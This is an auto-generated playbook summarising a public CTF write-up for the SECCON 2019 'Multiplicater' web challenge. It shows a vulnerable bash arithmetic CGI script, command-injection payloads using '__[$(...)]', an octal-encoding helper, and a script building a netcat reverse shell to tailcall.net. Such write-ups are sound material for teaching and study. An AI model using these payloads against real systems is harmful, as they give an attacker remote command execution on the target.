# Multiplicater (web, 457p, 10 solved)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7A0374E8B977BCE6`
> Repository: p4-team/ctf
> Original path: 2019-10-19-seccon/multiplicater/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2019-10-19-seccon/multiplicater/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2019 10 19 Seccon
**Difficulty:** 

## Description

Public 2019 10 19 seccon write-up for Multiplicater (web, 457p, 10 solved).

## Concept

Public 2019 10 19 seccon write-up for Multiplicater (web, 457p, 10 solved).

## Objective

Reproduce the documented solution for Multiplicater (web, 457p, 10 solved) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
typeset -i var1
typeset -i var2

POST_STRING=$(cat)

var1="$(echo $POST_STRING|awk -F'&' '{print $1}'|awk -F'=' '{print $2}'| nkf -w --url-input|tr -d a-zA-Z)"
var2="$(echo $POST_STRING|awk -F'&' '{print $2}'|awk -F'=' '{print $2}'| nkf -w --url-input|tr -d a-zA-Z)"

echo  "$var1" '*' "$var2 = $((var1 * var2))"
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
typeset -i var1
x='$(touch hacked)'
var1="$(echo $x)"
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
typeset -i var1
x='__[$(touch hacked)]'
var1="$(echo $x)"
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```python
def encode(string):
    x = ["$'\\" + str(oct(ord(c)))[1:] + "'" for c in string]
    return "".join(x)
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```python
def main():
    echo = encode("echo")
    bash = encode("bash")
    payload = encode("nc tailcall.net 6666 | bash | nc tailcall.net 7777")
    pattern = "__[$(%s %s|%s)]" % (echo, payload, bash)
    print(pattern)

main()
```

## Source

- Repository: `p4-team/ctf`
- Path: `2019-10-19-seccon/multiplicater/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2019-10-19-seccon/multiplicater/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
